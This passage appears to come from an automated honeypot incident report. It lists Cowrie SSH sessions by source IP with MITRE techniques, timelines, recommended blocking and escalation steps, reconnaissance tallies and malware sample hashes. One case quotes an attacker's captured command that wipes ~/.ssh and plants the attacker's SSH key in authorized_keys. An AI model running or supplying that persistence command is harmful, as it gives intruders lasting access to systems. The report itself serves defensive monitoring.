| `2026-12-19 04:30:41` | `cowrie.log.closed` |
| `2026-12-19 04:30:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `104.248.37[.]165` to AbuseIPDB if not already reported
- [ ] Block `104.248.37[.]165` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ad1029091f6a

| Field | Detail |
|---|---|
| **Source IP** | `189.244.76[.]18` |
| **First Seen** | 2026-12-19 05:08 |
| **Last Seen** | 2026-12-19 05:08 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 05:08:16` | `cowrie.session.connect` |
| `2026-12-19 05:08:16` | `cowrie.client.version` |
| `2026-12-19 05:08:17` | `cowrie.client.kex` |
| `2026-12-19 05:08:20` | `cowrie.login.success` |
| `2026-12-19 05:08:21` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `189.244.76[.]18` to AbuseIPDB if not already reported
- [ ] Block `189.244.76[.]18` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5119c2bb183e

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-19 05:08 |
| **Last Seen** | 2026-12-19 05:08 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 05:08:38` | `cowrie.session.connect` |
| `2026-12-19 05:08:38` | `cowrie.client.version` |
| `2026-12-19 05:08:38` | `cowrie.client.kex` |
| `2026-12-19 05:08:39` | `cowrie.login.success` |
| `2026-12-19 05:08:39` | `cowrie.direct-tcpip.request` |
| `2026-12-19 05:08:39` | `cowrie.direct-tcpip.ja4` |
| `2026-12-19 05:08:39` | `cowrie.direct-tcpip.data` |
| `2026-12-19 05:08:39` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-0323db6363aa

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-19 05:10 |
| **Last Seen** | 2026-12-19 05:10 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 05:10:30` | `cowrie.session.connect` |
| `2026-12-19 05:10:30` | `cowrie.client.version` |
| `2026-12-19 05:10:30` | `cowrie.client.kex` |
| `2026-12-19 05:10:30` | `cowrie.login.success` |
| `2026-12-19 05:10:30` | `cowrie.direct-tcpip.request` |
| `2026-12-19 05:10:30` | `cowrie.direct-tcpip.ja4` |
| `2026-12-19 05:10:30` | `cowrie.direct-tcpip.data` |
| `2026-12-19 05:10:31` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1dc9884d4d45

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-19 05:13 |
| **Last Seen** | 2026-12-19 05:13 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 05:13:08` | `cowrie.session.connect` |
| `2026-12-19 05:13:08` | `cowrie.client.version` |
| `2026-12-19 05:13:08` | `cowrie.client.kex` |
| `2026-12-19 05:13:08` | `cowrie.login.success` |
| `2026-12-19 05:13:08` | `cowrie.direct-tcpip.request` |
| `2026-12-19 05:13:08` | `cowrie.direct-tcpip.ja4` |
| `2026-12-19 05:13:08` | `cowrie.direct-tcpip.data` |
| `2026-12-19 05:13:08` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-faee485c32fc

| Field | Detail |
|---|---|
| **Source IP** | `67.52.95[.]38` |
| **First Seen** | 2026-12-19 05:36 |
| **Last Seen** | 2026-12-19 05:37 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 05:36:56` | `cowrie.session.connect` |
| `2026-12-19 05:36:56` | `cowrie.client.version` |
| `2026-12-19 05:36:56` | `cowrie.client.kex` |
| `2026-12-19 05:36:56` | `cowrie.login.success` |
| `2026-12-19 05:36:57` | `cowrie.session.params` |
| `2026-12-19 05:36:57` | `cowrie.command.input` |
| `2026-12-19 05:36:57` | `cowrie.command.failed` |
| `2026-12-19 05:36:57` | `cowrie.log.closed` |
| `2026-12-19 05:36:58` | `cowrie.session.params` |
| `2026-12-19 05:36:58` | `cowrie.command.input` |
| `2026-12-19 05:36:58` | `cowrie.session.file_download` |
| `2026-12-19 05:36:58` | `cowrie.log.closed` |
| `2026-12-19 05:37:00` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `67.52.95[.]38` to AbuseIPDB if not already reported
- [ ] Block `67.52.95[.]38` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-35e6e5a391ff

| Field | Detail |
|---|---|
| **Source IP** | `67.52.95[.]38` |
| **First Seen** | 2026-12-19 05:36 |
| **Last Seen** | 2026-12-19 05:36 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-19 05:36:58` | `cowrie.session.connect` |
| `2026-12-19 05:36:58` | `cowrie.client.version` |
| `2026-12-19 05:36:59` | `cowrie.client.kex` |
| `2026-12-19 05:36:59` | `cowrie.login.success` |
| `2026-12-19 05:36:59` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `67.52.95[.]38` to AbuseIPDB if not already reported
- [ ] Block `67.52.95[.]38` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (55) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-4a382a129762 | HIGH | `165.154.67[.]147` | 2026-12-19 05:48 | Y | 0 | 0 | `T1078 · T1592` |
| IR-942d139e8a94 | HIGH | `123.232.130[.]92` | 2026-12-19 05:53 | Y | 1 | 0 | `T1078` |
| IR-726d684be1f0 | HIGH | `195.178.110[.]26` | 2026-12-19 06:06 | Y | 1 | 0 | `T1078 · T1592` |
| IR-6c690b5d2d3c | HIGH | `178.48.115[.]77` | 2026-12-19 06:13 | Y | 3 | 0 | `T1078 · T1083 · T1592` |
| IR-97091dd874f7 | HIGH | `45.198.224[.]192` | 2026-12-19 06:32 | Y | 2 | 0 | `T1078` |
| IR-c9c46d607632 | HIGH | `77.90.185[.]29` | 2026-12-19 07:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-acd7bfd378d3 | HIGH | `80.94.95[.]118` | 2026-12-19 07:16 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2ca65aace437 | HIGH | `138.226.239[.]234` | 2026-12-19 07:21 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c3da4328e8dd | HIGH | `199.165.159[.]65` | 2026-12-19 07:32 | Y | 3 | 0 | `T1078` |
| IR-93527f3d6aec | HIGH | `45.79.207[.]110` | 2026-12-19 07:40 | Y | 3 | 0 | `T1078` |
| IR-c30c41de8833 | HIGH | `195.178.110[.]26` | 2026-12-19 08:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-1c7f120b82b8 | HIGH | `221.132.21[.]185` | 2026-12-19 08:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9da899645f5f | HIGH | `68.71.241[.]33` | 2026-12-19 08:14 | Y | 23 | 0 | `T1003.008 · T1078 · T1083` |
| IR-02fdfe4d55ec | HIGH | `172.236.228[.]222` | 2026-12-19 08:18 | Y | 3 | 0 | `T1078` |
| IR-1d0d5c59c7ef | HIGH | `172.203.149[.]63` | 2026-12-19 08:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-74a9d236c1a1 | HIGH | `103.248.120[.]6` | 2026-12-19 08:48 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-8684c61dcfe8 | HIGH | `103.248.120[.]6` | 2026-12-19 08:48 | Y | 0 | 0 | `T1078 · T1592` |
| IR-35875d88ca62 | HIGH | `45.198.224[.]192` | 2026-12-19 08:51 | Y | 2 | 0 | `T1078` |
| IR-051045a9cef6 | HIGH | `77.239.124[.]227` | 2026-12-19 09:05 | Y | 1 | 0 | `T1078 · T1592` |
| IR-5c6ce9760f3f | HIGH | `138.226.239[.]234` | 2026-12-19 09:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d5215fdcba08 | HIGH | `138.226.239[.]233` | 2026-12-19 09:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2a735992651c | HIGH | `137.63.147[.]16` | 2026-12-19 09:47 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5083a4acd81a | HIGH | `172.235.40[.]131` | 2026-12-19 09:52 | Y | 3 | 0 | `T1078` |
| IR-cfe08fb88745 | HIGH | `195.178.110[.]26` | 2026-12-19 10:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-d6565a476a74 | HIGH | `20.116.34[.]103` | 2026-12-19 10:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a0b0c4552f99 | HIGH | `103.112.54[.]86` | 2026-12-19 10:05 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b38a09c7fb11 | HIGH | `80.240.126[.]166` | 2026-12-19 10:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d324609b671c | HIGH | `103.86.198[.]162` | 2026-12-19 10:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9eacae1e733e | HIGH | `91.185.75[.]244` | 2026-12-19 10:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4ee635ba99e1 | HIGH | `43.136.74[.]216` | 2026-12-19 10:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-48d8966fa185 | HIGH | `187.141.71[.]166` | 2026-12-19 10:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a5558d377a20 | HIGH | `103.77.210[.]80` | 2026-12-19 10:16 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b0bfdeecc6e2 | HIGH | `125.124.42[.]183` | 2026-12-19 10:30 | Y | 24 | 0 | `T1078 · T1083 · T1592` |
| IR-227c9122f842 | HIGH | `112.197.2[.]116` | 2026-12-19 10:50 | Y | 1 | 0 | `T1078 · T1592` |
| IR-cb3fbb1ad919 | HIGH | `125.124.42[.]183` | 2026-12-19 10:56 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6b65a9321c60 | HIGH | `144.22.238[.]238` | 2026-12-19 10:59 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0789e71ad1e6 | HIGH | `45.198.224[.]192` | 2026-12-19 11:11 | Y | 2 | 0 | `T1078` |
| IR-8a5431e7e8ed | HIGH | `103.239.38[.]237` | 2026-12-19 11:16 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5cc60dac815b | HIGH | `5.187.44[.]27` | 2026-12-19 11:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0e017ec185f3 | HIGH | `138.226.239[.]234` | 2026-12-19 11:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-48d350d25080 | HIGH | `77.90.185[.]29` | 2026-12-19 11:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d1515b2607ac | HIGH | `80.94.95[.]118` | 2026-12-19 11:21 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1c7dc1fb880a | HIGH | `138.226.239[.]234` | 2026-12-19 13:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4e826333246e | HIGH | `45.198.224[.]192` | 2026-12-19 13:25 | Y | 2 | 0 | `T1078` |
| IR-c1589d05a1b7 | HIGH | `94.20.62[.]126` | 2026-12-19 13:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ad16ba623789 | HIGH | `80.94.95[.]118` | 2026-12-19 13:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f28d43f0a459 | HIGH | `181.23.42[.]26` | 2026-12-19 13:30 | Y | 0 | 0 | `T1078 · T1592` |
| IR-29ddaa6302f8 | HIGH | `161.248.189[.]72` | 2026-12-19 13:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d409cbd7de00 | HIGH | `191.255.205[.]179` | 2026-12-19 13:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a3962d3b133b | HIGH | `165.154.200[.]214` | 2026-12-19 13:38 | Y | 0 | 0 | `T1078 · T1592` |
| IR-33f23ccdd385 | HIGH | `179.95.180[.]168` | 2026-12-19 13:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fe628e86362c | HIGH | `158.178.141[.]16` | 2026-12-19 13:40 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-529490a00d20 | HIGH | `158.178.141[.]16` | 2026-12-19 13:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-482771e8ab5d | HIGH | `77.239.124[.]213` | 2026-12-19 13:46 | Y | 1 | 0 | `T1078 · T1592` |
| IR-3ca7fa4dd14a | HIGH | `77.239.124[.]213` | 2026-12-19 14:00 | Y | 1 | 0 | `T1078 · T1592` |

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `186.195.16[.]41` | **3** | 2026-12-19 10:59 | 2026-12-19 14:46 | 3m | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | **2** | 2026-12-19 09:54 | 2026-12-19 10:26 | 3m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2026-12-19 03:28 | 2026-12-19 04:01 | 1m | 0 | `T1592` | 🟢 LOW |
| `2.57.122[.]209` | **2** | 2026-12-19 05:10 | 2026-12-19 06:19 | 0m | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | **2** | 2026-12-19 13:43 | 2026-12-19 14:45 | 0m | 0 | `T1592` | 🟢 LOW |
| `102.206.209[.]213` | 1 | 2026-12-19 12:28 | 2026-12-19 12:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `104.238.118[.]239` | 1 | 2026-12-19 13:49 | 2026-12-19 13:50 | 49s | 0 | `T1592` | 🟢 LOW |
| `104.248.128[.]185` | 1 | 2026-12-19 04:30 | 2026-12-19 04:30 | 20s | 0 | `T1592` | 🟢 LOW |
| `107.4.147[.]247` | 1 | 2026-12-19 03:28 | 2026-12-19 03:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `131.221.65[.]249` | 1 | 2026-12-19 13:20 | 2026-12-19 13:20 | 0s | 0 | `T1592` | 🟢 LOW |
| `138.197.189[.]197` | 1 | 2026-12-19 04:30 | 2026-12-19 04:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `148.153.56[.]174` | 1 | 2026-12-19 08:41 | 2026-12-19 08:42 | 15s | 0 | `T1592` | 🟢 LOW |
| `164.92.248[.]94` | 1 | 2026-12-19 04:30 | 2026-12-19 04:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | 1 | 2026-12-19 13:22 | 2026-12-19 13:23 | 47s | 0 | `T1592` | 🟢 LOW |
| `165.22.26[.]55` | 1 | 2026-12-19 04:30 | 2026-12-19 04:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `166.62.41[.]96` | 1 | 2026-12-19 04:02 | 2026-12-19 04:02 | 5s | 0 | `T1592` | 🟢 LOW |
| `171.105.200[.]69` | 1 | 2026-12-19 05:53 | 2026-12-19 05:53 | 9s | 0 | `T1592` | 🟢 LOW |
| `172.105.128[.]11` | 1 | 2026-12-19 05:36 | 2026-12-19 05:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.202.106[.]185` | 1 | 2026-12-19 12:20 | 2026-12-19 12:20 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.235.40[.]131` | 1 | 2026-12-19 09:52 | 2026-12-19 09:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]222` | 1 | 2026-12-19 08:18 | 2026-12-19 08:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `175.30.48[.]153` | 1 | 2026-12-19 05:53 | 2026-12-19 05:53 | 1s | 0 | `T1592` | 🟢 LOW |
| `18.218.118[.]203` | 1 | 2026-12-19 03:14 | 2026-12-19 03:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.247.137[.]45` | 1 | 2026-12-19 03:26 | 2026-12-19 03:26 | 2s | 0 | `T1592` | 🟢 LOW |
| `185.247.137[.]64` | 1 | 2026-12-19 04:14 | 2026-12-19 04:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-19 06:03 | 2026-12-19 06:04 | 82s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-19 08:18 | 2026-12-19 08:20 | 84s | 0 | `T1592` | 🟢 LOW |
| `189.244.76[.]18` | 1 | 2026-12-19 05:08 | 2026-12-19 05:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `190.154.113[.]153` | 1 | 2026-12-19 13:03 | 2026-12-19 13:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `195.170.195[.]202` | 1 | 2026-12-19 09:09 | 2026-12-19 09:09 | 13s | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]26` | 1 | 2026-12-19 06:03 | 2026-12-19 06:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `199.165.159[.]33` | 1 | 2026-12-19 04:12 | 2026-12-19 04:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.115.99[.]68` | 1 | 2026-12-19 13:47 | 2026-12-19 13:47 | 30s | 0 | `T1592` | 🟢 LOW |
| `20.65.145[.]193` | 1 | 2026-12-19 10:03 | 2026-12-19 10:03 | 9s | 0 | `T1592` | 🟢 LOW |
| `20.98.163[.]31` | 1 | 2026-12-19 06:00 | 2026-12-19 06:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `209.38.217[.]18` | 1 | 2026-12-19 04:29 | 2026-12-19 04:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `3.130.168[.]2` | 1 | 2026-12-19 04:17 | 2026-12-19 04:17 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.176[.]64` | 1 | 2026-12-19 04:28 | 2026-12-19 04:28 | 4s | 0 | `T1592` | 🟢 LOW |
| `35.210.19[.]110` | 1 | 2026-12-19 03:24 | 2026-12-19 03:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.31[.]160` | 1 | 2026-12-19 05:15 | 2026-12-19 05:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.78[.]230` | 1 | 2026-12-19 02:59 | 2026-12-19 02:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.236.156[.]79` | 1 | 2026-12-19 02:58 | 2026-12-19 02:58 | 2s | 0 | `T1592` | 🟢 LOW |
| `38.253.43[.]83` | 1 | 2026-12-19 04:02 | 2026-12-19 04:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-19 08:08 | 2026-12-19 08:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.115[.]134` | 1 | 2026-12-19 07:40 | 2026-12-19 07:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]110` | 1 | 2026-12-19 13:39 | 2026-12-19 13:39 | 0s | 0 | `T1592` | 🟢 LOW |
| `46.101.187[.]116` | 1 | 2026-12-19 08:46 | 2026-12-19 08:46 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]181` | 1 | 2026-12-19 03:59 | 2026-12-19 03:59 | 4s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]197` | 1 | 2026-12-19 06:57 | 2026-12-19 06:57 | 2s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]92` | 1 | 2026-12-19 05:36 | 2026-12-19 05:36 | 2s | 0 | `T1592` | 🟢 LOW |
| `65.49.1[.]10` | 1 | 2026-12-19 09:35 | 2026-12-19 09:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.116.252[.]157` | 1 | 2026-12-19 04:09 | 2026-12-19 04:09 | 8s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]110` | 1 | 2026-12-19 14:50 | 2026-12-19 14:50 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]189` | 1 | 2026-12-19 09:43 | 2026-12-19 09:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]64` | 1 | 2026-12-19 04:55 | 2026-12-19 04:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-19 07:23 | 2026-12-19 07:25 | 120s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-19 11:43 | 2026-12-19 11:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `71.6.146[.]186` | 1 | 2026-12-19 11:33 | 2026-12-19 11:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-19 03:56 | 2026-12-19 03:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-19 08:43 | 2026-12-19 08:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-19 12:17 | 2026-12-19 12:17 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]213` | 1 | 2026-12-19 13:45 | 2026-12-19 13:45 | 8s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]227` | 1 | 2026-12-19 09:04 | 2026-12-19 09:04 | 8s | 0 | `T1592` | 🟢 LOW |
| `79.108.231[.]53` | 1 | 2026-12-19 06:34 | 2026-12-19 06:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `81.103.109[.]59` | 1 | 2026-12-19 06:03 | 2026-12-19 06:03 | 0s | 0 | `T1592` | 🟢 LOW |
| `84.54.71[.]52` | 1 | 2026-12-19 11:37 | 2026-12-19 11:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-19 03:40 | 2026-12-19 03:40 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.155.15[.]188` | 1 | 2026-12-19 07:46 | 2026-12-19 07:46 | 10s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]23` | 1 | 2026-12-19 14:24 | 2026-12-19 14:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `86.54.31[.]44` | 1 | 2026-12-19 11:55 | 2026-12-19 11:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `89.125.124[.]157` | 1 | 2026-12-19 10:52 | 2026-12-19 10:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `89.248.172[.]12` | 1 | 2026-12-19 06:12 | 2026-12-19 06:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `89.248.172[.]33` | 1 | 2026-12-19 06:12 | 2026-12-19 06:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `89.39.155[.]177` | 1 | 2026-12-19 10:24 | 2026-12-19 10:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `93.123.109[.]181` | 1 | 2026-12-19 03:00 | 2026-12-19 03:00 | 6s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
